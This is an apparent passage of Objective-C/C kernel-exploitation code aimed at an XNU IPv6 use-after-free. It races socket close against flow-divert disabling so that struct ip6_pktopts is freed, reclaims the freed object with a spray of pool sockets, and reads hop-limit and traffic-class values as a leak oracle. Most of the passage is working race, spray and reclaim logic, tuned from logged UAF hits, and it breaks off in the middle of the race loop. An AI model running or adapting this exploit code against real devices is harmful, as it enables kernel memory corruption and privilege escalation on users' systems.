    [[ProbeLog shared] log:@"snduafR: done rounds=%llu tfail=%llu sfail=%llu cerr=%llu inside=%llu stuck=%llu spray_avg=%.1f spray_zero=%llu rx1=%llu rx2=%llu other=%llu opts_cmsg=%llu r2only=%llu r1only=%llu both=%llu none=%llu",
        rounds, token_fail, send_fail, close_err, inside, stuck,
        spray_n ? (double)spray_ok_sum / (double)spray_n : 0.0, spray_zero,
        rx_rec1, rx_rec2, rx_other, rx_opts, rx_r2only, rx_r1only, rx_both, rx_none];
    for (int i = 0; i < nb; i++) {
        struct snd_bstat *st = &bs[i];
        if (!st->n) continue;
        [[ProbeLog shared] log:@"snduafR: bucketR %d delay~%llu-%lluus n=%llu inside=%llu sfail=%llu cerr=%llu close_us <10:%llu 10-30:%llu 30-100:%llu 100-300:%llu >=300:%llu avg_send=%.1f avg_close=%.1f",
            i, (unsigned long long)(lo_us + (uint64_t)i * step_us),
            (unsigned long long)(lo_us + (uint64_t)(i + 1) * step_us),
            st->n, st->inside, st->send_err, st->close_err,
            st->cb[0], st->cb[1], st->cb[2], st->cb[3], st->cb[4],
            st->n ? (double)st->sum_send_us / (double)st->n : 0.0,
            st->n ? (double)st->sum_close_us / (double)st->n : 0.0];
    }

    for (int i = 0; i < SND_POOL_N; i++) {
        if (g_pool_fds[i] >= 0) close(g_pool_fds[i]);
    }
    snd_write_last(@"snduafR: done");
    close(rx);
    close(kfd);
    [[ProbeLog shared] log:@"snduafR: end"];
}

// ---------------------------------------------------------------------------
// IPv6 optp UAF probe helpers: udp6_output keeps optp = in6p->in6p_outputopts
// (raw pointer, no ref) across socket_unlock(so,0) and ip6_output(m, optp,...).
// in6_pcbdetach does ip6_freepcbopts(in6p_outputopts); in6p_outputopts=NULL.
// So the same close-vs-disable race frees struct ip6_pktopts (kalloc_type).
// Observable oracle on IPv6 loopback: opt->ip6po_hlim / tclass set the packet's
// hop limit / traffic class; receiver gets them via IPV6_RECVHOPLIMIT/TCLASS.
// ---------------------------------------------------------------------------
#ifndef IPV6_TCLASS
#define IPV6_TCLASS 36
#endif
#ifndef IPV6_UNICAST_HOPS
#define IPV6_UNICAST_HOPS 4
#endif
#ifndef IPV6_RECVTCLASS
#define IPV6_RECVTCLASS 35
#endif
#ifndef IPV6_RECVHOPLIMIT
#define IPV6_RECVHOPLIMIT 37
#endif
#define SND_IPV6_HOPLIMIT_3542 47
#define SND_IPV6_HOPLIMIT_2292 20
/* RFC2292 PKTOPTIONS: setsockopt with a 1-byte buffer fails ip6_setpktopts
 * (m_len < CMSG_LEN(0)) after ip6_pcbopts has cleared+freed in6p_outputopts
 * and set *pktopt=NULL; returns EINVAL. Used to reset pool sockets. */
#ifndef SND_IPV6_2292PKTOPTIONS
#define SND_IPV6_2292PKTOPTIONS 25
#endif

struct snd_rx6count {
    int total, rec1, rec2, other;
    int rec1_h55, rec1_h77, rec1_hother;
    /* tclass categories: 42 = original opt (ip6po_tclass=0x2A);
     * 77 = legacy pool opt (ip6po_tclass=77); 100..115 = pool-reclaimed opt
     * whose TCLASS encodes the pool fd index (SND_SPRAY_TC_BASE+fd);
     * other = cleared/stale. */
    int rec1_t42, rec1_t77, rec1_tother;
    int rec1_tpool, rec1_tpool_val;
    int rec1_pool_idx[4], rec1_pool_n;
    int rec2_t42, rec2_t77, rec2_tother;
    int rec2_hlim, rec2_tclass;
    int oth_h[8], oth_t[8], oth_n;
    int s1_h[4], s1_t[4], s1_n;
    int s2_h[4], s2_t[4], s2_n;
    /* routing header cmsg (IPV6_RECVRTHDR, unprivileged) */
    int rec1_rthdr, rec2_rthdr;
    int r1_rth_len, r1_rth_h[4];
    int r2_rth_len, r2_rth_h[4];
    /* hop-by-hop cmsg (IPV6_RECVHOPOPTS; privileged-gated in ip6_ctloutput) */
    int rec1_hbhcmsg;
};

static int snd_pool6_reset(void) {
    uint8_t dummy = 0;
    int ok = 0;
    for (int i = 0; i < SND_POOL_N; i++) {
        int pfd = g_pool_fds[i];
        if (pfd >= 0) {
            errno = 0;
            int r = setsockopt(pfd, IPPROTO_IPV6, SND_IPV6_2292PKTOPTIONS, &dummy, 1);
            /* expected: -1/EINVAL; opt was cleared/freed and in6p_outputopts=NULL */
            if (r != 0 && errno == EINVAL) ok++;
        }
    }
    return ok;
}

static void snd_rx6_drain(int rx, struct snd_rx6count *c) {
    memset(c, 0, sizeof *c);
    c->rec2_hlim = -1;
    c->rec2_tclass = -1;
    c->r1_rth_len = -1;
    c->r2_rth_len = -1;
    for (int i = 0; i < 256; i++) {
        uint8_t buf[2048];
        union {
            struct cmsghdr align;
            uint8_t raw[512];
        } ctl;
        memset(&ctl, 0, sizeof ctl);
        struct iovec iov;
        iov.iov_base = buf;
        iov.iov_len = sizeof buf;
        struct msghdr mh;
        memset(&mh, 0, sizeof mh);
        mh.msg_iov = &iov;
        mh.msg_iovlen = 1;
        mh.msg_control = ctl.raw;
        mh.msg_controllen = sizeof ctl.raw;
        ssize_t n = recvmsg(rx, &mh, MSG_DONTWAIT);
        if (n < 0) break;
        c->total++;
        int hlim = -1, tclass = -1, rthlen = -1, hbhseen = 0;
        int rthb[4] = {0};
        for (struct cmsghdr *cm = CMSG_FIRSTHDR(&mh); cm != NULL; cm = CMSG_NXTHDR(&mh, cm)) {
            if (cm->cmsg_level != IPPROTO_IPV6) continue;
            if (cm->cmsg_type == SND_IPV6_HOPLIMIT_3542 || cm->cmsg_type == SND_IPV6_HOPLIMIT_2292) {
                if (cm->cmsg_len >= CMSG_LEN(sizeof(int))) memcpy(&hlim, CMSG_DATA(cm), sizeof(int));
            } else if (cm->cmsg_type == IPV6_TCLASS) {
                if (cm->cmsg_len >= CMSG_LEN(sizeof(int))) memcpy(&tclass, CMSG_DATA(cm), sizeof(int));
            } else if (cm->cmsg_type == SND_IPV6_HOPOPTS && cm->cmsg_len >= CMSG_LEN(0)) {
                hbhseen = 1;
            } else if (cm->cmsg_type == SND_IPV6_RTHDR && cm->cmsg_len >= CMSG_LEN(0)) {
                rthlen = (int)(cm->cmsg_len - CMSG_LEN(0));
                size_t cp = (size_t)rthlen < 4 ? (size_t)rthlen : 4;
                if (cp > 0) memcpy(rthb, CMSG_DATA(cm), cp);
            }
        }
        if (n >= 1 && buf[0] == 0x41) {
            c->rec1++;
            if (hlim == 55) c->rec1_h55++;
            else if (hlim == 77) c->rec1_h77++;
            else c->rec1_hother++;
            if (tclass == 42) c->rec1_t42++;
            else if (tclass == 77) c->rec1_t77++;
            else if (tclass >= SND_SPRAY_TC_BASE && tclass < SND_SPRAY_TC_BASE + SND_POOL_N) {
                c->rec1_tpool++;
                c->rec1_tpool_val = tclass;
                if (c->rec1_pool_n < 4) {
                    c->rec1_pool_idx[c->rec1_pool_n++] = tclass - SND_SPRAY_TC_BASE;
                }
            } else {
                c->rec1_tother++;
                if (c->oth_n < 8) { c->oth_h[c->oth_n] = hlim; c->oth_t[c->oth_n] = tclass; c->oth_n++; }
            }
            if (hbhseen) c->rec1_hbhcmsg++;
            if (c->s1_n < 4) { c->s1_h[c->s1_n] = hlim; c->s1_t[c->s1_n] = tclass; c->s1_n++; }
            if (rthlen >= 0) {
                c->rec1_rthdr++;
                if (c->r1_rth_len < 0) { c->r1_rth_len = rthlen; memcpy(c->r1_rth_h, rthb, sizeof rthb); }
            }
        } else if (n >= 1 && buf[0] == 0x42) {
            c->rec2++;
            if (tclass == 42) c->rec2_t42++;
            else if (tclass == 77) c->rec2_t77++;
            else c->rec2_tother++;
            if (c->s2_n == 0) { c->rec2_hlim = hlim; c->rec2_tclass = tclass; }
            if (c->s2_n < 4) { c->s2_h[c->s2_n] = hlim; c->s2_t[c->s2_n] = tclass; c->s2_n++; }
            if (rthlen >= 0) {
                c->rec2_rthdr++;
                if (c->r2_rth_len < 0) { c->r2_rth_len = rthlen; memcpy(c->r2_rth_h, rthb, sizeof rthb); }
            }
        } else {
            c->other++;
        }
    }
}

static int snd_make_udp6(void) {
    int u = socket(AF_INET6, SOCK_DGRAM, 0);
    if (u < 0) return -1;
    int sb = 32768;
    (void)setsockopt(u, SOL_SOCKET, SO_SNDBUF, &sb, sizeof sb);
    struct sockaddr_in6 a;
    memset(&a, 0, sizeof a);
    a.sin6_len = sizeof a;
    a.sin6_family = AF_INET6;
    a.sin6_addr = in6addr_any;
    a.sin6_port = 0;
    (void)bind(u, (struct sockaddr *)&a, sizeof a);
    return u;
}

static int snd_set_v6_orig(int u, int tclass, int hlim) {
    int tc = tclass, hl = hlim;
    int r1 = setsockopt(u, IPPROTO_IPV6, IPV6_TCLASS, &tc, sizeof tc);
    int e1 = errno;
    int r2 = setsockopt(u, IPPROTO_IPV6, IPV6_UNICAST_HOPS, &hl, sizeof hl);
    int e2 = errno;
    if (r1 != 0) errno = e1;
    else if (r2 != 0) errno = e2;
    return (r1 == 0 && r2 == 0) ? 0 : -1;
}

static int snd_attach_group_token(int u, uint32_t unit) {
    uint8_t tok[64];
    size_t tl = 0;
    uint32_t zero = 0;
    tl += snd_put_tlv(tok + tl, SND_TLV_CTL_UNIT, &zero, 4);
    uint32_t aggb = htonl(1u << (unit - 1));
    tl += snd_put_tlv(tok + tl, 26, &aggb, 4);
    return setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tl);
}

static void snd_loopback6_single(struct sockaddr_in6 *dst6, uint32_t group, int rx,
                                 const char *tag, int tclass, int hlim) {
    struct snd_rx6count c0;
    snd_rx6_drain(rx, &c0);
    int u = snd_make_udp6();
    if (u < 0) {
        [[ProbeLog shared] log:@"snduafR6: %s socket fail errno=%d", tag, errno];
        return;
    }
    if (hlim >= 0 || tclass >= 0) {
        if (hlim < 0) hlim = -1;
        if (tclass < 0) tclass = -1;
        int r;
        if (tclass >= 0 && hlim >= 0) r = snd_set_v6_orig(u, tclass, hlim);
        else {
            int v = (hlim >= 0) ? hlim : 77;
            int opt = (hlim >= 0) ? IPV6_UNICAST_HOPS : IPV6_UNICAST_HOPS;
            r = setsockopt(u, IPPROTO_IPV6, opt, &v, sizeof v);
        }
        [[ProbeLog shared] log:@"snduafR6: %s setv6 tclass=%d hlim=%d -> ret=%d errno=%d(%s)",
            tag, tclass, hlim, r, (r == 0 ? 0 : errno), (r == 0 ? "ok" : strerror(errno))];
        if (r != 0) { close(u); return; }
    }
    if (snd_attach_group_token(u, group) != 0) {
        [[ProbeLog shared] log:@"snduafR6: %s token fail errno=%d", tag, errno];
        close(u);
        return;
    }
    static uint8_t pay1[1024];
    memset(pay1, 0x41, sizeof pay1);
    errno = 0;
    ssize_t sr = sendto(u, pay1, sizeof pay1, 0, (struct sockaddr *)dst6, sizeof *dst6);
    [[ProbeLog shared] log:@"snduafR6: %s sendto(1024)->%zd errno=%d", tag, sr, errno];
    usleep(100000);
    struct snd_rx6count c;
    snd_rx6_drain(rx, &c);
    [[ProbeLog shared] log:@"snduafR6: %s rx total=%d rec1=%d h55=%d h77=%d hoth=%d t42=%d t77=%d toth=%d sample_h=%d,%d,%d sample_t=%d,%d,%d",
        tag, c.total, c.rec1, c.rec1_h55, c.rec1_h77, c.rec1_hother,
        c.rec1_t42, c.rec1_t77, c.rec1_tother,
        c.s1_n > 0 ? c.s1_h[0] : -1, c.s1_n > 1 ? c.s1_h[1] : -1, c.s1_n > 2 ? c.s1_h[2] : -1,
        c.s1_n > 0 ? c.s1_t[0] : -1, c.s1_n > 1 ? c.s1_t[1] : -1, c.s1_n > 2 ? c.s1_t[2] : -1];
    close(u);
}

/* Validate output handling of IPV6_RTHDR on 27.0.1: TCP-style sticky
 * setsockopt(IPV6_RTHDR, type0 segleft=1 ::1) + flow-divert unit token.
 * Receiver has IPV6_RECVRTHDR so a delivered packet's cmsg is logged.
 * If the 27.0.1 output path rejects routing headers (EINVAL drop), rec1=0. */
static void snd_loopback6_rthdr(struct sockaddr_in6 *dst6, uint32_t group, int rx,
                                const char *tag) {
    struct snd_rx6count c0;
    snd_rx6_drain(rx, &c0);
    int u = snd_make_udp6();
    if (u < 0) {
        [[ProbeLog shared] log:@"snduafR6: %s socket fail errno=%d", tag, errno];
        return;
    }
    int tc = 0x2A;
    (void)setsockopt(u, IPPROTO_IPV6, IPV6_TCLASS, &tc, sizeof tc);
    uint8_t rth[24];
    memset(rth, 0, sizeof rth);
    rth[1] = 2; rth[2] = 0; rth[3] = 1;
    memcpy(rth + 8, &in6addr_loopback, 16);
    errno = 0;
    int rr = setsockopt(u, IPPROTO_IPV6, SND_IPV6_RTHDR, rth, (socklen_t)sizeof rth);
    int re = (rr == 0) ? 0 : errno;
    [[ProbeLog shared] log:@"snduafR6: %s setsockopt(IPV6_RTHDR len=24) -> ret=%d errno=%d(%s)",
        tag, rr, re, rr == 0 ? "ok" : strerror(re)];
    if (rr != 0) { close(u); return; }
    if (snd_attach_group_token(u, group) != 0) {
        [[ProbeLog shared] log:@"snduafR6: %s token fail errno=%d", tag, errno];
        close(u);
        return;
    }
    static uint8_t pay1[1024];
    memset(pay1, 0x41, sizeof pay1);
    errno = 0;
    ssize_t sr = sendto(u, pay1, sizeof pay1, 0, (struct sockaddr *)dst6, sizeof *dst6);
    [[ProbeLog shared] log:@"snduafR6: %s sendto(1024)->%zd errno=%d", tag, sr, errno];
    usleep(100000);
    struct snd_rx6count c;
    snd_rx6_drain(rx, &c);
    [[ProbeLog shared] log:@"snduafR6: %s rx total=%d rec1=%d t42=%d t77=%d toth=%d rthseen=%d rthlen=%d rth0=%02x%02x%02x%02x sample_h=%d sample_t=%d",
        tag, c.total, c.rec1, c.rec1_t42, c.rec1_t77, c.rec1_tother,
        c.rec1_rthdr, c.r1_rth_len,
        (unsigned)c.r1_rth_h[0], (unsigned)c.r1_rth_h[1], (unsigned)c.r1_rth_h[2], (unsigned)c.r1_rth_h[3],
        c.s1_n > 0 ? c.s1_h[0] : -1, c.s1_n > 0 ? c.s1_t[0] : -1];
    close(u);
}

/* Validate whether an unprivileged receiver can get the IPV6_HOPOPTS cmsg
 * (rx socket had IPV6_RECVHOPOPTS attempted in setup). Sends one loopback
 * packet with an 8-byte all-Pad1 hop-by-hop header. If rec1_hbhcmsg>0 the
 * kernel accepted the receive option for uid 501 (leak channel candidate for
 * an ip6po_hbh sub-buffer UAF); if 0, IN6P_HOPOPTS stayed off (privileged). */
static void snd_loopback6_hbh(struct sockaddr_in6 *dst6, uint32_t group, int rx,
                              const char *tag) {
    struct snd_rx6count c0;
    snd_rx6_drain(rx, &c0);
    int u = snd_make_udp6();
    if (u < 0) {
        [[ProbeLog shared] log:@"snduafR6: %s socket fail errno=%d", tag, errno];
        return;
    }
    int tc = 0x2A;
    (void)setsockopt(u, IPPROTO_IPV6, IPV6_TCLASS, &tc, sizeof tc);
    uint8_t hbh[8];
    memset(hbh, 0, sizeof hbh);   /* nxt=0, hdr ext len=0 -> 8 bytes, Pad1 opts */
    errno = 0;
    int hr = setsockopt(u, IPPROTO_IPV6, SND_IPV6_HOPOPTS, hbh, (socklen_t)sizeof hbh);
    int he = (hr == 0) ? 0 : errno;
    [[ProbeLog shared] log:@"snduafR6: %s setsockopt(IPV6_HOPOPTS len=8) -> ret=%d errno=%d(%s)",
        tag, hr, he, hr == 0 ? "ok" : strerror(he)];
    if (hr != 0) { close(u); return; }
    if (snd_attach_group_token(u, group) != 0) {
        [[ProbeLog shared] log:@"snduafR6: %s token fail errno=%d", tag, errno];
        close(u);
        return;
    }
    static uint8_t pay1[1024];
    memset(pay1, 0x41, sizeof pay1);
    errno = 0;
    ssize_t sr = sendto(u, pay1, sizeof pay1, 0, (struct sockaddr *)dst6, sizeof *dst6);
    [[ProbeLog shared] log:@"snduafR6: %s sendto(1024)->%zd errno=%d", tag, sr, errno];
    usleep(100000);
    struct snd_rx6count c;
    snd_rx6_drain(rx, &c);
    [[ProbeLog shared] log:@"snduafR6: %s rx total=%d rec1=%d t42=%d t77=%d toth=%d hbhcmsg=%d rthseen=%d sample_h=%d sample_t=%d",
        tag, c.total, c.rec1, c.rec1_t42, c.rec1_t77, c.rec1_tother, c.rec1_hbhcmsg,
        c.rec1_rthdr, c.s1_n > 0 ? c.s1_h[0] : -1, c.s1_n > 0 ? c.s1_t[0] : -1];
    close(u);
}

void ProbeSndReclaim6(void) {
    [[ProbeLog shared] log:@"snduafR6: start"];
    snd_write_last(@"snduafR6: begin");

    int ie = 0;
    uint32_t fd_id = snd_resolve("com.apple.flow-divert", &ie);
    [[ProbeLog shared] log:@"snduafR6: resolve flow-divert id=%u errno=%d", fd_id, ie];
    if (!fd_id) return;
    uint32_t kunit = 0;
    int ce = 0;
    int kfd = snd_connect_unit(fd_id, SND_FD_SENTINEL, &kunit, &ce);
    [[ProbeLog shared] log:@"snduafR6: kctl connect sentinel -> %s fd=%d unit=%u errno=%d",
        kfd >= 0 ? "OK" : "FAIL", kfd, kunit, ce];
    if (kfd < 0) return;
    snd_send_group_init(kfd, "init");

    int rx = socket(AF_INET6, SOCK_DGRAM, 0);
    if (rx < 0) {
        [[ProbeLog shared] log:@"snduafR6: rx socket fail errno=%d", errno];
        close(kfd);
        return;
    }
    struct sockaddr_in6 rxaddr;
    memset(&rxaddr, 0, sizeof rxaddr);
    rxaddr.sin6_len = sizeof rxaddr;
    rxaddr.sin6_family = AF_INET6;
    rxaddr.sin6_addr = in6addr_loopback;
    rxaddr.sin6_port = 0;
    if (bind(rx, (struct sockaddr *)&rxaddr, sizeof rxaddr) != 0) {
        [[ProbeLog shared] log:@"snduafR6: rx bind fail errno=%d", errno];
        close(rx);
        close(kfd);
        return;
    }
    socklen_t rxl = sizeof rxaddr;
    memset(&rxaddr, 0, sizeof rxaddr);
    if (getsockname(rx, (struct sockaddr *)&rxaddr, &rxl) != 0) {
        [[ProbeLog shared] log:@"snduafR6: rx getsockname fail errno=%d", errno];
        close(rx);
        close(kfd);
        return;
    }
    int on = 1;
    (void)setsockopt(rx, IPPROTO_IPV6, IPV6_RECVHOPLIMIT, &on, sizeof on);
    (void)setsockopt(rx, IPPROTO_IPV6, IPV6_RECVTCLASS, &on, sizeof on);
    (void)setsockopt(rx, IPPROTO_IPV6, IPV6_RECVRTHDR, &on, sizeof on);
    errno = 0;
    int rhbh = setsockopt(rx, IPPROTO_IPV6, IPV6_RECVHOPOPTS, &on, sizeof on);
    [[ProbeLog shared] log:@"snduafR6: rx setsockopt(IPV6_RECVHOPOPTS) ret=%d errno=%d (0=attempted, cmsg only if unprivileged apply)",
        rhbh, (rhbh == 0 ? 0 : errno)];
    int rx_rb = 4 << 20;
    (void)setsockopt(rx, SOL_SOCKET, SO_RCVBUF, &rx_rb, sizeof rx_rb);
    int rx_fl = fcntl(rx, F_GETFL, 0);
    if (rx_fl >= 0) (void)fcntl(rx, F_SETFL, rx_fl | O_NONBLOCK);

    struct sockaddr_in6 dst6;
    memset(&dst6, 0, sizeof dst6);
    dst6.sin6_len = sizeof dst6;
    dst6.sin6_family = AF_INET6;
    dst6.sin6_addr = in6addr_loopback;
    dst6.sin6_port = rxaddr.sin6_port;
    [[ProbeLog shared] log:@"snduafR6: rxport=%u", (unsigned)ntohs(rxaddr.sin6_port)];

    // Find reactive flow-divert unit for IPv6.
    uint32_t reactive_unit = 0;
    static uint8_t cpay[2048];
    memset(cpay, 0x43, sizeof cpay);
    for (uint32_t unit = 1; unit < 31 && reactive_unit == 0; unit++) {
        int su = snd_make_udp6();
        if (su < 0) break;
        if (snd_attach_group_token(su, unit) != 0) { close(su); continue; }
        errno = 0;
        ssize_t cs = sendto(su, cpay, 1024, 0, (struct sockaddr *)&dst6, sizeof dst6);
        if (cs != 1024) { close(su); continue; }
        usleep(80000);
        int soerr = -1;
        socklen_t sl = sizeof soerr;
        (void)getsockopt(su, SOL_SOCKET, SO_ERROR, &soerr, &sl);
        uint8_t tb[160];
        socklen_t tgl = sizeof tb;
        errno = 0;
        int tgr = getsockopt(su, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tb, &tgl);
        errno = 0;
        ssize_t v = sendto(su, cpay, 5, 0, (struct sockaddr *)&dst6, sizeof dst6);
        [[ProbeLog shared] log:@"snduafR6: probe unit=%u token_attached soerr=%d tget=%d errno=%d send5=%zd",
            unit, soerr, tgr, errno, v];
        if (tgr != 0 && v == 5) reactive_unit = unit;
        close(su);
    }
    [[ProbeLog shared] log:@"snduafR6: reactive_unit=%u", reactive_unit];
    if (reactive_unit == 0) {
        snd_write_last(@"snduafR6: no reactive unit");
        close(rx);
        close(kfd);
        return;
    }

    // Validate hoplimit/tclass oracle with single-shot disables.
    {
        struct snd_rx6count rc0;
        snd_rx6_drain(rx, &rc0);
        snd_loopback6_single(&dst6, reactive_unit, rx, "loop6A", 0x2A, 55);
        /* simulate pool-reclaimed opt: ip6po_tclass=77, ip6po_hlim=-1, header
         * hlim still 55 from sender's in6p_hops -> expect sample_h=55 sample_t=77 */
        snd_loopback6_single(&dst6, reactive_unit, rx, "loop6B", 77, 55);
        snd_rx6_drain(rx, &rc0);
        snd_loopback6_rthdr(&dst6, reactive_unit, rx, "loop6R");
        snd_rx6_drain(rx, &rc0);
        snd_loopback6_hbh(&dst6, reactive_unit, rx, "loop6H");
        snd_rx6_drain(rx, &rc0);
    }

    // Calibration: socket has NO IPv6 options (in6p_outputopts==NULL) and we
    // wait 1ms after flip before close, so calibration cannot trigger the UAF.
    static uint8_t rpay1[2048], rpay2[2048];
    memset(rpay1, 0x41, sizeof rpay1);
    memset(rpay2, 0x42, sizeof rpay2);
    uint64_t flip_min = ~0ull, flip_max = 0, flip_sum = 0;
    int flip_n = 0;
    for (int i = 0; i < 16; i++) {
        int u = snd_make_udp6();
        if (u < 0) break;
        if (snd_attach_group_token(u, reactive_unit) != 0) { close(u); continue; }
        uint64_t ts = snd_now_ns();
        ssize_t s1 = sendto(u, rpay1, 1024, 0, (struct sockaddr *)&dst6, sizeof dst6);
        ssize_t s2 = (s1 == 1024) ? sendto(u, rpay2, 1024, 0, (struct sockaddr *)&dst6, sizeof dst6) : -1;
        uint64_t te = snd_now_ns();
        if (s1 != 1024 || s2 != 1024) { close(u); continue; }
        uint64_t flip_t = 0;
        for (;;) {
            uint8_t tb[160];
            socklen_t tgl = sizeof tb;
            errno = 0;
            int r = getsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tb, &tgl);
            if (r != 0) { flip_t = snd_now_ns(); break; }
            if (snd_now_ns() - te > 3000000ull) break;
            for (int z = 0; z < 200; z++) snd_pause();
        }
        if (flip_t) {
            uint64_t f_us = (flip_t - ts) / 1000;
            if (f_us < flip_min) flip_min = f_us;
            if (f_us > flip_max) flip_max = f_us;
            flip_sum += f_us;
            flip_n++;
            if (i < 12) {
                [[ProbeLog shared] log:@"snduafR6: calib %d sendto_ret_us=%llu flip_from_sig_us=%llu",
                    i, (unsigned long long)((te - ts) / 1000), (unsigned long long)f_us];
            }
        } else {
            [[ProbeLog shared] log:@"snduafR6: calib %d no flip within 3ms", i];
        }
        usleep(1000);
        close(u);
        usleep(2000);
    }
    [[ProbeLog shared] log:@"snduafR6: calib n=%d min_us=%llu max_us=%llu avg_us=%llu", flip_n,
        (unsigned long long)(flip_n ? flip_min : 0), (unsigned long long)flip_max,
        (unsigned long long)(flip_n ? flip_sum / (uint64_t)flip_n : 0)];
    {
        struct snd_rx6count rc0;
        snd_rx6_drain(rx, &rc0);
    }

    // Pool of bare IPv6 UDP sockets. Each round the main thread frees their
    // in6p_outputopts via IPV6_2292PKTOPTIONS(1B)->EINVAL (ip6_pcbopts clears
    // and kfree_type's it, in6p_outputopts=NULL), then closer sets
    // IPV6_TCLASS=77 after close(fd), which goes through ip6_pcbopt and does
    // kalloc_type(struct ip6_pktopts) -- same type/zone as the freed target opt.
    int s6b = snd_build_spray6_ctl();
    atomic_store(&g_spray6_ok, (s6b == 0) ? 1 : 0);
    [[ProbeLog shared] log:@"snduafR6: spray6 ctl build rc=%d len=%u (TCLASS=100+fd +PKTINFO::1+RTHDR type0 segleft=1 ::1) ok=%d",
        s6b, (unsigned)g_spray6_ctl_len, atomic_load(&g_spray6_ok)];

    int pool_ok = 0;
    for (int i = 0; i < SND_POOL_N; i++) {
        g_pool_fds[i] = socket(AF_INET6, SOCK_DGRAM, 0);
        if (g_pool_fds[i] >= 0) pool_ok++;
    }
    atomic_store(&g_pool_n, SND_POOL_N);
    atomic_store(&g_spray_mode, 2);
    atomic_store(&g_spray_ok, 0);
    atomic_store(&g_c2_ns, 0);
    [[ProbeLog shared] log:@"snduafR6: pool sockets ok=%d/%d", pool_ok, SND_POOL_N];
    if (pool_ok == 0) { close(rx); close(kfd); return; }

    atomic_store(&g_closer_req, 0);
    atomic_store(&g_closer_done, 0);
    atomic_store(&g_closer_stop, 0);
    atomic_store(&g_flip_req, 0);
    atomic_store(&g_flip_stop, 0);
    atomic_store(&g_flip_quiesce, 0);
    atomic_store(&g_flip_winner_fd, -1);
    pthread_t cth;
    if (pthread_create(&cth, NULL, snd_closer_thread, NULL) != 0) {
        [[ProbeLog shared] log:@"snduafR6: pthread_create closer failed"];
        close(rx);
        close(kfd);
        return;
    }
    pthread_t fth;
    int fth_ok = (pthread_create(&fth, NULL, snd_flipper_thread, NULL) == 0);
    [[ProbeLog shared] log:@"snduafR6: flipper thread %s (PKTOPTIONS north<->rthdr toggle on pool fds; focus fd once HITPOOL seen)", fth_ok ? "OK" : "FAIL"];

    /* Productive close-delay window: all observed UAF hits (TOTH/R2ONLY) had
     * delay ~40..160us; provider finishes the flow-divert flush well before
     * ~500us. Sweep 5..350us densely (step ~3us) instead of the wide
     * 0..928us range (which wasted ~75% of rounds on no-hit delays). */
    uint64_t lo_us = 5, hi_us = 350;
    if (flip_n && flip_min + 250 > hi_us) hi_us = flip_min + 250;
    if (hi_us > 500) hi_us = 500;
    int nb = (int)((hi_us - lo_us) / 3);
    if (nb < 8) nb = 8;
    if (nb > SND_NBUCKET2) nb = SND_NBUCKET2;
    uint64_t step_us = (hi_us - lo_us + (uint64_t)nb - 1) / (uint64_t)nb;
    if (step_us < 1) step_us = 1;
    [[ProbeLog shared] log:@"snduafR6: race start range=[%llu..%llu]us nb=%d step=%lluus reactive_unit=%u pool=%d",
        (unsigned long long)lo_us, (unsigned long long)hi_us, nb, (unsigned long long)step_us,
        reactive_unit, SND_POOL_N];
    snd_write_last(@"snduafR6: race start");

    struct snd_bstat bs[SND_NBUCKET2];
    memset(bs, 0, sizeof bs);
    uint64_t rounds = 0, token_fail = 0, send_fail = 0, close_err = 0, inside = 0, stuck = 0;
    uint64_t cb_all[5] = {0};
    uint64_t spray_ok_sum = 0, spray_n = 0, spray_zero = 0;
    uint64_t rx1 = 0, rx1_h55 = 0, rx1_h77 = 0, rx1_hoth = 0, rx2 = 0, rxother = 0;
    uint64_t rx1_t42 = 0, rx1_t77 = 0, rx1_tother = 0;
    uint64_t rx2_t42 = 0, rx2_t77 = 0, rx2_tother = 0;
    uint64_t rx1_rth = 0, rx2_rth = 0;
    uint64_t rx1_hpool = 0;
    uint64_t hpfds[SND_POOL_N];
    memset(hpfds, 0, sizeof hpfds);
    uint64_t hit77_logged = 0, toth_logged = 0, reset_bad = 0, r2only_logged = 0, rth_logged = 0;
    uint64_t hitpool_logged = 0;
    double t_start = snd_now_s();
    double t_end = t_start + SND_MAX_SECS;
    double t_last_log = t_start;
    int seq = 0;
    uint64_t tfail_logged = 0, optfail_logged = 0, detail_logs = 0;

    while (snd_now_s() < t_end) {
        if (rounds > 0) {
            int rr = snd_pool6_reset();
            if (rounds == 1) {
                [[ProbeLog shared] log:@"snduafR6: pool reset test (IPV6_2292PKTOPTIONS len=1) EINVAL=%d/%d", rr, SND_POOL_N];
            }
            if (rr != SND_POOL_N) reset_bad++;
        }
        int u = snd_make_udp6();
        if (u < 0) { token_fail++; continue; }
        if (snd_set_v6_orig(u, 0x2A, 55) != 0) {
            token_fail++;
            if (optfail_logged < 8) {
                optfail_logged++;
                [[ProbeLog shared] log:@"snduafR6: set_v6_orig fail errno=%d(%s) round=%llu",
                    errno, strerror(errno), rounds];
            }
            close(u);
            if (token_fail > 2000) break;
            continue;
        }
        if (snd_attach_group_token(u, reactive_unit) != 0) {
            token_fail++;
            if (tfail_logged < 8) {
                tfail_logged++;
                [[ProbeLog shared] log:@"snduafR6: token FAIL errno=%d(%s) round=%llu",
                    errno, strerror(errno), rounds];
            }
            close(u);
            if (token_fail > 2000) break;
            continue;
        }

        int b = (int)(rounds % (uint64_t)nb);
        uint64_t jit = (uint64_t)(rand() % (int)(step_us * 1000));
        uint64_t delay_ns = (lo_us + (uint64_t)b * step_us) * 1000 + jit;
        if (delay_ns > hi_us * 1000) delay_ns = hi_us * 1000;
        int bidx = (int)((delay_ns / 1000 - lo_us) / step_us);
        if (bidx < 0) bidx = 0;
        if (bidx >= nb) bidx = nb - 1;

        atomic_store_explicit(&g_closer_fd, u, memory_order_relaxed);
        atomic_store_explicit(&g_closer_delay_ns, delay_ns, memory_order_relaxed);
        uint64_t tsig = snd_now_ns();
        atomic_store_explicit(&g_sig_ns, tsig, memory_order_relaxed);
        int myseq = ++seq;
        atomic_store_explicit(&g_closer_req, myseq, memory_order_release);

        errno = 0;
        ssize_t s1 = sendto(u, rpay1, 1024, 0, (struct sockaddr *)&dst6, sizeof dst6);
        ssize_t s2 = (s1 == 1024) ? sendto(u, rpay2, 1024, 0, (struct sockaddr *)&dst6, sizeof dst6) : -1;
        uint64_t tret = snd_now_ns();
        if (s1 != 1024 || s2 != 1024) send_fail++;

        uint64_t w0 = snd_now_ns();
        int done;
        for (;;) {
            done = atomic_load_explicit(&g_closer_done, memory_order_acquire);
            if (done == myseq) break;
            if (snd_now_ns() - w0 > 60000000ull) break;
            snd_pause();
        }
        if (done != myseq) {
            stuck++;
